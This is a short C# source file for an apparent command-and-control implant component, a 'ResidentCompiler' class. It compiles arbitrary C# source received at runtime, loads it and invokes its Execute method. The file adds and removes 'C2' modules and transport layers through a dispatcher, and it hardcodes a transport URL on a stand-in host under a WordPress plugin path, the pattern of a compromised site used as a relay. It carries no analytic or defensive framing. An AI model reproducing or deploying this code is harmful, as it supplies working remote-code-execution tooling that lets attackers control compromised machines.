using System;
using System.CodeDom.Compiler;
using System.Collections.Generic;
using Microsoft.CSharp;

public class ResidentCompiler {
    readonly Dictionary<string, System.Reflection.Assembly> modules = new Dictionary<string, System.Reflection.Assembly>();
    readonly List<string> transports = new List<string>();
    public ResidentCompiler() { transports.Add("http://replacement.example.invalid/wcnnp/wp-content/plugins/advanced-custom-fields-pro/acd.php"); }
    public object Execute(string name, string sourceText) {
        var settings = new CompilerParameters();
        settings.GenerateInMemory = false;
        settings.GenerateExecutable = false;
        if (sourceText.StartsWith("// Refs:")) {
            var line = sourceText.Split('\n')[0];
            settings.ReferencedAssemblies.AddRange(line.Substring(8).Trim().Split(','));
        }
        using (var compiler = new CSharpCodeProvider()) {
            var result = compiler.CompileAssemblyFromSource(settings, sourceText);
            if (result.Errors.HasErrors) throw new InvalidOperationException();
            modules[name] = result.CompiledAssembly;
            return result.CompiledAssembly.GetType(name).GetMethod("Execute").Invoke(null, null);
        }
    }
    public object Dispatch(string operation, string name, string sourceText) {
        switch (operation) {
            case "Execute": return Execute(name, sourceText);
            case "AddC2Mod": return Execute(name, sourceText);
            case "RemoveC2Mod": modules.Remove(name); return null;
            case "RemoveC2Layer": transports.Remove(sourceText); return null;
            case "Stop": modules.Clear(); return null;
            default: throw new ArgumentException();
        }
    }
}
